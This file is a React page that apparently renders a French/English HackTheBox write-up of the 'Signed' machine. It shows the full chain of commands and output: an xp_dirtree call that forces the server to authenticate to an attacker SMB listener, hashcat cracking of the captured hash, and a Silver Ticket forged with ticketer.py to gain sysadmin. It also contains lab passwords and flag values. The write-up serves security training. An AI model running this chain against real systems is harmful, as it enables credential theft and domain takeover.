import { Terminal, Key, Database, Shield } from "lucide-react";
import { RevealFlagBlock } from "@/components/RevealFlag";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Signed | Writeup HTB | 0xbbuddha",
  description: "Writeup de la machine Signed (HackTheBox, Medium, Windows) – MSSQL, NTLM, Silver Ticket.",
};

export default function WriteupSignedPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Signed"
        description={<T fr="Capture NTLM via xp_dirtree, crack d'un compte MSSQL et Silver Ticket pour reprendre la main sur la machine. On démarre avec des identifiants MSSQL et on pivote jusqu'à SYSTEM." en="NTLM capture through xp_dirtree, cracking an MSSQL account and a Silver Ticket to take over the machine. We start with MSSQL credentials and pivot all the way to SYSTEM." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Signed" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Medium" },
          { label: "Date", value: "2026-02-18" },
        ]}
        logo={{ src: "/htb-signed.png", alt: "Signed HTB machine avatar" }}
      />

      <article className="mt-8 space-y-10">

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            1. Reconnaissance
          </>} en={<><Terminal className="size-5 text-primary" /> 1. Reconnaissance</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Un scan Nmap montre un seul port ouvert : <strong>1433</strong> (Microsoft SQL Server 2022).
            Le certificat SSL est auto-signé. On récupère aussi des infos NTLM (domaine SIGNED.HTB, DC01).
          </>} en={<>An Nmap scan shows a single open port: <strong>1433</strong> (Microsoft SQL Server 2022). The SSL certificate is self-signed. We also get NTLM info (SIGNED.HTB domain, DC01).</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nmap -Pn -sC -sV 10.10.11.90 -T5`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`Nmap scan report for signed.htb (10.10.11.90)
PORT     STATE SERVICE  VERSION
1433/tcp open  ms-sql-s Microsoft SQL Server 2022 16.00.1000.00; RTM
| ms-sql-info:
|   10.10.11.90:1433:
|     Version: Microsoft SQL Server 2022 RTM (16.00.1000.00)
| ms-sql-ntlm-info:
|   Target_Name: SIGNED
|   NetBIOS_Domain_Name: SIGNED
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: SIGNED.HTB
|   DNS_Computer_Name: DC01.SIGNED.HTB`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            2. Accès MSSQL (compte scott)
          </>} en={<><Database className="size-5 text-primary" /> 2. MSSQL access (scott account)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            On valide les identifiants avec <strong>NetExec (nxc)</strong> en auth locale, puis on énumère les RID du domaine pour lister les utilisateurs et groupes.
          </>} en={<>We validate the credentials with <strong>NetExec (nxc)</strong> using local auth, then enumerate the domain RIDs to list users and groups.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`nxc mssql 10.10.11.90 -u scott -p 'Sm230#C5NatH' --local-auth`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`MSSQL  10.10.11.90  1433  DC01  [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:SIGNED.HTB)
MSSQL  10.10.11.90  1433  DC01  [+] DC01\\scott:Sm230#C5NatH`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande (énumération RID)" en="Command (RID enumeration)" />}>
{`nxc mssql 10.10.11.90 -u scott -p 'Sm230#C5NatH' --local-auth --rid-brute`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`MSSQL  10.10.11.90  1433  DC01  [+] DC01\\scott:Sm230#C5NatH
512: SIGNED\\Domain Admins    513: SIGNED\\Domain Users
515: SIGNED\\Domain Computers 516: SIGNED\\Domain Controllers
1103: SIGNED\\mssqlsvc         1104: SIGNED\\HR
1105: SIGNED\\IT               1106: SIGNED\\Finance
1107: SIGNED\\Developers       1108: SIGNED\\Support
1109: SIGNED\\oliver.mills     1110: SIGNED\\emma.clark
... (autres utilisateurs)`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande (serveurs liés)" en="Command (linked servers)" />}>
{`nxc mssql 10.10.11.90 -u scott -p 'Sm230#C5NatH' --local-auth -q "EXEC sp_linkedservers"`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`SRV_NAME: DC01
SRV_PROVIDERNAME: SQLNCLI
SRV_PRODUCT: SQL Server
SRV_DATASOURCE: DC01`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Serveur lié <strong>DC01</strong>. Connexion en interactif avec Impacket :
          </>} en={<>Linked server <strong>DC01</strong>. Interactive connection with Impacket:</>} /></p>
          <CodeBlock title="Connexion MSSQL (Impacket mssqlclient.py)">
{`mssqlclient.py 'signed.htb/scott:Sm230#C5NatH@10.10.11.90'`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            3. Capture NTLM (xp_dirtree)
          </>} en={<><Key className="size-5 text-primary" /> 3. NTLM capture (xp_dirtree)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Depuis la session MSSQL, on force le serveur à se connecter à notre partage SMB via <strong>xp_dirtree</strong> (ou xp_fileexist). Le service MSSQL s’exécute sous le compte <strong>SIGNED\mssqlsvc</strong> : on récupère donc son hash Net-NTLMv2. Sur notre machine, on lance un listener (ex. <code className="rounded bg-muted px-1">responder</code> ou <code className="rounded bg-muted px-1">ntlmrelayx</code>) sur un partage (ex. 10.10.17.228).
          </>} en={<>From the MSSQL session, we make the server connect to our SMB share with <strong>xp_dirtree</strong> (or xp_fileexist). The MSSQL service runs as <strong>SIGNED\mssqlsvc</strong>, so we get its Net-NTLMv2 hash. On our side, we start a listener (e.g. <code className="rounded bg-muted px-1">responder</code> or <code className="rounded bg-muted px-1">ntlmrelayx</code>) on a share (e.g. 10.10.17.228).</>} /></p>
          <CodeBlock title="Depuis mssqlclient (remplacer par ton IP)">
{`xp_dirtree \\\\10.10.17.228\\share`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (Responder / listener SMB)" en="Output (Responder / SMB listener)" />}>
{`[SMB] NTLMv2-SSP Client   : 10.10.11.90
[SMB] NTLMv2-SSP Username : SIGNED\\mssqlsvc
[SMB] NTLMv2-SSP Hash     : mssqlsvc::SIGNED:87c79215452c07cf:A72260EA605DF5FD0F37EB8D03C62E4D:0101000000000000...`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Sauvegarder le hash dans <code className="rounded bg-muted px-1">hash.txt</code> pour hashcat -m 5600.
          </>} en={<>Save the hash in <code className="rounded bg-muted px-1">hash.txt</code> for hashcat -m 5600.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            4. Crack du hash (hashcat)
          </>} en={<><Key className="size-5 text-primary" /> 4. Cracking the hash (hashcat)</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Mode <strong>5600</strong> = Net-NTLMv2. Une fois cracké, on se connecte en domaine avec <strong>SIGNED\mssqlsvc</strong>.
          </>} en={<>Mode <strong>5600</strong> = Net-NTLMv2. Once cracked, we log in to the domain as <strong>SIGNED\mssqlsvc</strong>.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`hashcat -m 5600 hash.txt ~/Downloads/rockyou.txt`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`Status...........: Cracked
Hash.Target......: mssqlsvc::SIGNED:87c79215452c07cf:...
Recovered........: 1/1 (100.00%)
Guess.Base.......: File (rockyou.txt)
purPLE9795!@`}
          </CodeBlock>
          <CodeBlock title={<T fr="Vérification des identifiants mssqlsvc" en="Checking the mssqlsvc credentials" />}>
{`nxc mssql 10.10.11.90 -u mssqlsvc -p 'purPLE9795!@'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`MSSQL  10.10.11.90  1433  DC01  [+] SIGNED.HTB\\mssqlsvc:purPLE9795!@`}
          </CodeBlock>
          <CodeBlock title={<T fr="Connexion MSSQL avec mssqlsvc (Windows auth)" en="MSSQL login as mssqlsvc (Windows auth)" />}>
{`mssqlclient.py mssqlsvc:'purPLE9795!@'@10.10.11.90 -windows-auth`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            5. Élévation de privilèges – Silver Ticket
          </>} en={<><Shield className="size-5 text-primary" /> 5. Privilege escalation: Silver Ticket</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Avec <strong>mssqlsvc</strong> on n’est pas sysadmin ; le groupe <strong>SIGNED\IT</strong> l’est. On forge un <strong>Silver Ticket</strong> pour le SPN <strong>MSSQLSvc/DC01.SIGNED.HTB</strong> en s’octroyant les droits IT, avec le NTLM hash du compte mssqlsvc.
          </>} en={<>As <strong>mssqlsvc</strong> we are not sysadmin; the <strong>SIGNED\IT</strong> group is. We forge a <strong>Silver Ticket</strong> for the SPN <strong>MSSQLSvc/DC01.SIGNED.HTB</strong>, granting ourselves the IT rights, with the mssqlsvc account&apos;s NTLM hash.</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`SELECT name FROM master.sys.server_principals WHERE IS_SRVROLEMEMBER('sysadmin', name) = 1;`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`name
-------------------------
sa
SIGNED\\IT
NT SERVICE\\SQLWriter
NT SERVICE\\Winmgmt
NT SERVICE\\MSSQLSERVER
NT SERVICE\\SQLSERVERAGENT`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`SELECT IS_SRVROLEMEMBER('sysadmin');`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`----
0`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            On récupère le <strong>NTLM hash</strong> (MD4 du mot de passe en UTF-16LE), le <strong>SID domaine</strong> via SUSER_SID, et les RID (IT = 1105, mssqlsvc = 1103).
          </>} en={<>We get the <strong>NTLM hash</strong> (MD4 of the UTF-16LE password), the <strong>domain SID</strong> through SUSER_SID, and the RIDs (IT = 1105, mssqlsvc = 1103).</>} /></p>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`echo -n 'purPLE9795!@' | iconv -f UTF-8 -t UTF-16LE | openssl md4 -provider legacy`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`MD4(stdin)= ef699384c3285c54128a3ee1ddb1a0cc`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande (dans MSSQL)" en="Command (in MSSQL)" />}>
{`SELECT SUSER_SID('SIGNED\\IT');`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`------------------------------------------------------------
0x0105000000000005150000005b7bb0f398aa2245ad4a1ca451040000`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            SID domaine : <strong>S-1-5-21-4088429403-1159899800-2753317549</strong>. On forge le ticket avec <strong>ticketer.py</strong> (Impacket).
          </>} en={<>Domain SID: <strong>S-1-5-21-4088429403-1159899800-2753317549</strong>. We forge the ticket with <strong>ticketer.py</strong> (Impacket).</>} /></p>
          <CodeBlock title={<T fr="Variables (à adapter selon ta cible)" en="Variables (adjust to your target)" />}>
{`DOMSID=S-1-5-21-4088429403-1159899800-2753317549
IT_RID=1105
MSSQLSVC_RID=1103
nthash=ef699384c3285c54128a3ee1ddb1a0cc`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`ticketer.py -nthash $nthash -domain-sid $DOMSID -domain SIGNED.HTB -spn MSSQLSvc/DC01.SIGNED.HTB -groups 512,$IT_RID -user-id $MSSQLSVC_RID mssqlsvc`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for SIGNED.HTB/mssqlsvc
[*] Signing/Encrypting final ticket
[*] Saving ticket in mssqlsvc.ccache`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`export KRB5CCNAME="$(pwd)/mssqlsvc.ccache"
mssqlclient.py -k 'signed.htb/mssqlsvc@dc01.signed.htb' -windows-auth -no-pass`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`[*] Encryption required, switching to TLS
[*] INFO(DC01): Changed database context to 'master'.
SQL (SIGNED\\mssqlsvc  dbo@master)>`}
          </CodeBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`select is_srvrolemember('sysadmin');`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`----
1`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            On est sysadmin : lecture des flags via <strong>OPENROWSET(BULK ...)</strong>.
          </>} en={<>We are sysadmin: reading the flags with <strong>OPENROWSET(BULK ...)</strong>.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 font-mono text-xl font-semibold"><T fr={<>
            6. Flags user.txt et root.txt
          </>} en={<>6. user.txt and root.txt flags</>} /></h2>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`SELECT * FROM OPENROWSET(BULK N'C:\\\\Users\\\\mssqlsvc\\\\Desktop\\\\user.txt', SINGLE_CLOB) AS t;`}
          </CodeBlock>
          <RevealFlagBlock title={<T fr="Résultat (user.txt)" en="Output (user.txt)" />} result>
{`BulkColumn
---------------------------------------
aa1a173856a36a9b27d4acb993950cc8`}
          </RevealFlagBlock>
          <CodeBlock title={<T fr="Commande" en="Command" />}>
{`SELECT * FROM OPENROWSET(BULK N'C:\\\\Users\\\\administrator\\\\Desktop\\\\root.txt', SINGLE_CLOB) AS t;`}
          </CodeBlock>
          <RevealFlagBlock title={<T fr="Résultat (root.txt)" en="Output (root.txt)" />} result>
{`BulkColumn
---------------------------------------
20560d505e2275bbd1ad59c3821d4360`}
          </RevealFlagBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Récap</>} en={<>Recap</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Recon : MSSQL 1433, domaine SIGNED.HTB</>} en={<>Recon: MSSQL 1433, SIGNED.HTB domain</>} /></li>
            <li><T fr={<>Accès initial : scott / Sm230#C5NatH sur MSSQL</>} en={<>Initial access: scott / Sm230#C5NatH on MSSQL</>} /></li>
            <li><T fr={<>Capture NTLM : xp_dirtree vers notre SMB → hash mssqlsvc</>} en={<>NTLM capture: xp_dirtree to our SMB → mssqlsvc hash</>} /></li>
            <li><T fr={<>Crack : hashcat -m 5600 → purPLE9795!@</>} en={<>Crack: hashcat -m 5600 → purPLE9795!@</>} /></li>
            <li><T fr={<>Privesc : Silver Ticket (nthash mssqlsvc + SPN MSSQLSvc, groupe IT) → sysadmin MSSQL</>} en={<>Privesc: Silver Ticket (mssqlsvc nthash + MSSQLSvc SPN, IT group) → MSSQL sysadmin</>} /></li>
            <li><T fr={<>Flags : OPENROWSET(BULK) pour user.txt et root.txt</>} en={<>Flags: OPENROWSET(BULK) for user.txt and root.txt</>} /></li>
          </ul>
        </section>
      </article>
    </div>
  );
}
